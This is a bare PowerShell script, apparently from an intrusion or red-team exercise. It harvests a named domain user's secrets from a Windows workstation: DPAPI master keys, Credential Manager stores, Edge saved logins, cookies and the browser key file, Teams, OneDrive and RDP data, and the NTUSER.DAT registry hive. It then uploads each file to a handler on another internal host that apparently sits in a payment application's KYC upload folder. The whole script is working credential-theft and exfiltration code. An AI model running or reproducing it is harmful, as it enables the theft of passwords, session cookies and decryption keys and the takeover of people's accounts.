$ErrorActionPreference='Continue'
$W='ws01'; $U='r.cruz'; $R="C:\Users\$U"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$sid=(Get-CimInstance Win32_UserAccount -Filter "Name='$U' AND Domain='MIZAN'").SID
"USER=$U SID=$sid"
$pairs=@()
if($sid){ $pairs += ,@("$R\AppData\Roaming\Microsoft\Protect\$sid","protect/"+$sid) }
$pairs += ,@("$R\AppData\Local\Microsoft\Credentials","cred_local")
$pairs += ,@("$R\AppData\Roaming\Microsoft\Credentials","cred_roam")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Local State","edge/Local State")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Login Data","edge/Login Data")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies","edge/Cookies")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Preferences","edge/Preferences")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Web Data","edge/Web Data")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\History","edge/History")
$pairs += ,@("$R\AppData\Local\Microsoft\OneDrive\settings","onedrive/settings")
$pairs += ,@("$R\AppData\Local\Microsoft\OneDrive\settings\Personal","onedrive/personal")
$pairs += ,@("$R\AppData\Local\Microsoft\Teams","teams/local")
$pairs += ,@("$R\AppData\Roaming\Microsoft\Teams","teams/roam")
$pairs += ,@("$R\AppData\Local\Microsoft\Terminal Server Client","rdp")
$pairs += ,@("$R\NTUSER.DAT","NTUSER.DAT")
$pairs += ,@("$R\AppData\Local\Packages","packages")
foreach($pr in $pairs){
  $src=$pr[0]; $tag=$pr[1]
  if(!(Test-Path -LiteralPath $src)){ continue }
  $files=@()
  if((Get-Item -LiteralPath $src) -is [System.IO.DirectoryInfo]){ $files=Get-ChildItem -LiteralPath $src -Recurse -File -EA 0 } else { $files=@(Get-Item -LiteralPath $src) }
  foreach($f in $files){
    $rel=($f.FullName.Substring($R.Length+1)) -replace '\\','__' -replace ' ','_'
    $n="i237_$W" + '__' + $rel
    if($n.Length -gt 180){ $n=$n.Substring(0,180) }
    $t=Join-Path $P $n
    $ok=$false
    try { [IO.File]::WriteAllBytes($t,[IO.File]::ReadAllBytes($f.FullName)); $ok=$true } catch { try { & cmd.exe /c "copy /b /y `"$($f.FullName)`" `"$t`"" 2>&1 | Out-Null; if((Get-Item $t -EA 0).Length -gt 0){$ok=$true} } catch {} }
    if($ok){ try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n,$t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $($_.Exception.Message) $n" } } else { "COPYFAIL $rel" }
  }
}
"=== END"
